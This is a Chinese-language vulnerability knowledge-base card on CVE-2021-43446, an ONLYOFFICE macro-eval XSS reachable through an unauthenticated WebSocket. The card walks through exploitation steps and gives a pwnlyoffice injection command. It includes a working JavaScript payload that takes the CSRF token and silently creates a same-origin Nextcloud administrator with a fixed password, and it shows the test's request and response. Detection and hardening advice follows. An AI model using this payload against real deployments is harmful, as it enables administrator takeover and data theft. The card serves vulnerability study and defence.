---
id: web-java-component-onlyoffice-macro-eval-xss-nextcloud-admin
title: ONLYOFFICE 文档宏 eval 型 XSS：通过未授权 WebSocket 把宏注入文档，受害者打开即执行，同源 Nextcloud 下静默创建管理员
type: scenario
domain: web
path: web/java/component
technique: onlyoffice-macro-eval-xss-same-origin-admin-creation
aliases:
- ONLYOFFICE 宏 XSS
- OnlyOffice macro XSS
- CVE-2021-43446
- OnlyOffice 存储型 XSS
- Nextcloud 静默管理员创建
- pwnlyoffice macro
tags:
- web
- onlyoffice
- xss
- macro
- nextcloud
- same-origin
- cve
cve:
- CVE-2021-43446
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: < 7.2（原文：7.2 版本发布修复）
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:07:46+08:00'
  notes: 已对照原文与图08-12逐图核对：宏编辑器(function(){...})();存根（图08）、pwnlyoffice macro注入alertbox.js（图09）、打开文档弹窗I am an injected alert box!（图10）、同源Nextcloud控制台取CSRF token并创建admin1643726204982管理员、groups:[admin]返回statuscode 200（图11/12）均与原文一致；CDocumentMacros.prototype.run的eval拼接代码逐字核对无误；CVE-2021-43446对应宏XSS正确；Nextcloud 30分钟密码确认窗口描述与原文一致。affected_versions按原文7.2修复标注。未执行PoC。
---

## 一句话结论

ONLYOFFICE 的文档宏本质是 JavaScript，执行逻辑是把宏内容拼进 `(function(){ var Api = window.g_asc_plugins.api; <value> })();` 后直接 `eval()`，没有沙箱。由于文档的所有操作都可通过未授权 WebSocket 完成，攻击者知道 docid 就能把一段恶意宏写进文档；受害者一打开文档，宏就在编辑器页面（与 Nextcloud 文档管理模块同源）执行任意 JS（CVE-2021-43446）。利用受害者的登录态与同源 Cookie，脚本可读取 Nextcloud 用户管理页的 CSRF token 并直接 POST 创建 `groups:["admin"]` 的新管理员——原文实测在受害者打开文档后静默创建出管理员账号。

## 原理

- **宏由 eval 执行**：`CDocumentMacros.prototype.run(sGuid)` 从文档数据 `JSON.parse(this.Data)` 中取 `macrosArray`，匹配 guid 后拼接
  `var script = "(function(){ var Api = window.g_asc_plugins.api;\n" + value + "\n})();"; eval(script);`
  宏 value 完全由文档内容控制，eval 在编辑器页面上下文执行，没有 iframe/Worker 沙箱或 CSP 隔离。
- **宏可远程写入**：文档编辑的全部动作（含宏列表）都通过 WebSocket 消息完成；结合未授权 WebSocket（CVE-2021-43447），攻击者只需 docid 即可向文档写入/修改宏，不需要受害者交互之外的任何凭据。文档被打开时宏自动运行（或按宏配置触发）。
- **同源放大**：原文测试环境用 ONLYOFFICE 官方 Docker compose 把它作为 Nextcloud 的编辑器，Document Server 模块与 Nextcloud 部署在同一源，因此宏 XSS 的 JS 以 Nextcloud 源执行，能读取受害者 Nextcloud 会话下的页面与接口。
- **Nextcloud 管理员创建链**：Nextcloud 的用户管理页 `/index.php/settings/users` 内嵌 CSRF token；脚本先从该页面的 DOM/接口取 `token`，再 POST 用户创建请求，body 中 `groups:["admin"]`、`subadmin:[]` 即可创建管理员。Nextcloud 对管理操作要求“最近 30 分钟内确认过密码”，但**确认密码的请求与实际管理操作是分离的**——只要受害者在 30 分钟窗口内确认过密码（正常使用中很常见），攻击者脚本可直接执行管理操作而无需密码。
- **为什么是存储型**：恶意宏持久化在文档数据结构里，任何打开该文档的已登录用户都会中招；配合未授权 WS，攻击者还可批量污染文档。
- **影响**：从“文档编辑器 XSS”升级为对文档管理系统（Nextcloud）的管理员接管，进而可读取/篡改全部文档、安装应用、横向移动。

## 触发条件

- ONLYOFFICE WebSocket 未授权或攻击者持有可用 JWT（默认密钥 `secret`）。
- 已知目标文档 docid（Referer/URL 泄露、文档列表 XSS、或 SQL 查询）。
- 目标部署启用宏插件（默认启用）且未禁用 `macros` 定制项。
- ONLYOFFICE 编辑器与目标业务（如 Nextcloud）同源部署（官方集成 compose 的默认形态）；跨源时 XSS 仍成立但无法直接读取业务系统会话。
- 受害者打开被注入宏的文档，且其会话在管理操作所需的密码确认窗口内（Nextcloud 为 30 分钟）。

## 利用步骤

1. 用未授权 WebSocket 连接目标文档，确认可发送宏相关消息（或直接用 `pwnlyoffice` 的 `macro` 子命令）。
2. 构造恶意宏 JS：读取当前页面/DOM 中的 CSRF token，向用户创建接口提交 `groups:["admin"]` 的新用户；必要时先探测 `/index.php/settings/users` 是否可达。
3. 通过 WebSocket 把宏写入目标文档（指定 guid / 自动运行）。
4. 等待受害者打开文档，宏在编辑器页面执行；在 Nextcloud 用户列表验证新管理员出现。
5. 用新管理员账号登录，接管文档管理系统。

## PoC

注入宏（pwnlyoffice）：

```text
./pwnlyoffice.py -u http://target/ -d <docid> macro macros/alertbox.js
# 原文验证载荷: alert("I am an injected alert box!")
```

宏 JS 执行后弹窗（原文截图）：编辑器页面弹出 `I am an injected alert box!`。

同源 Nextcloud 管理员创建的 JS 结构（示意，按实际接口调整）：

```javascript
(async () => {
  // 1) 取用户管理页 CSRF token（同源，带受害者 Cookie）
  const html = await (await fetch('/index.php/settings/users')).text();
  const token = html.match(/data-requesttoken="([^"]+)"/)?.[1] || '';
  // 2) 创建管理员（Nextcloud 用户创建接口；requesttoken 放请求头/参数）
  await fetch('/index.php/settings/users', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded',
              'requesttoken': token},
    body: new URLSearchParams({
      userid: 'admin' + Date.now(),
      password: 'PwnlyOffice123!',
      displayName: 'admin',
      email: 'attacker@example.com',
      groups: 'admin',
      subadmin: '',
      quota: 'default',
      language: 'en'
    })
  });
})();
```

原文实测请求体与响应：

```json
{"userid":"admin1643726204982","password":"PwnlyOffice123!","displayName":"admin",
 "email":"asdasdfasdf@asdfqwq.com","groups":["admin"],"subadmin":[],
 "quota":"default","language":"en"}
// -> {"ocs":{"meta":{"status":"ok","statuscode":200,"message":"OK"},"data":{"id":"admin1643726204982"}}}
```

## 变体与关联

- **宏触发方式**：打开文档自动运行、或诱导受害者点击宏；`macrosArray` 按 guid 匹配，可写入多条。
- **同源判定**：Document Server 与业务系统同源时 XSS 可直接带业务 Cookie；跨源部署时仍可做钓鱼/键盘记录/内部接口探测，但需浏览器 CORS/跨源限制绕过。
- **Nextcloud 密码确认窗口**：原文提到 30 分钟窗口内管理操作免再次确认密码，且确认请求与管理请求分离；不属于 OnlyOffice 漏洞，但决定了 XSS 后的利用效率。
- **其它组件链**：未授权 WebSocket 与默认签名密钥（[[web-java-component-onlyoffice-websocket-unauth-document-download]]）、转换器 SSRF（[[web-java-component-onlyoffice-converter-ssrf-metadata]]）、转换器 Zip Slip RCE（[[web-java-component-onlyoffice-x2t-docx-zipslip-so-hijack-rce]]）。
- **通用存储型 XSS 卡**：见 web/generic/xss 目录；本卡的特异点是“宏值 → eval”这一 sink 与同源管理系统的组合利用。

## 检测与防御

- **配置**：升级 7.2；在编辑器定制中禁用宏插件（`customization.macros=false`）；启用 WebSocket JWT 且使用随机密钥；不把 Document Server 与业务系统同源部署（至少不同站点/不同 Cookie 域）。
- **检测**：文档数据中出现含 `fetch(`/`XMLHttpRequest`/`document.cookie`/`token` 的宏；用户管理日志出现异常新管理员（随机用户名、注册后立即使用）；同一文档被大量账号打开且宏自动运行；编辑器页面 CSP 违规上报。
- **缓解**：对编辑器页面加严格 CSP（禁止 inline/eval）；把 OnlyOffice 放在独立域名并隔离 Cookie；Nextcloud 侧对管理员创建加二次确认/审批与告警；文档更新走审计与版本对比。
- **响应**：发现恶意宏文档后回滚文档版本、禁用宏插件、吊销新建管理员并审计其操作。
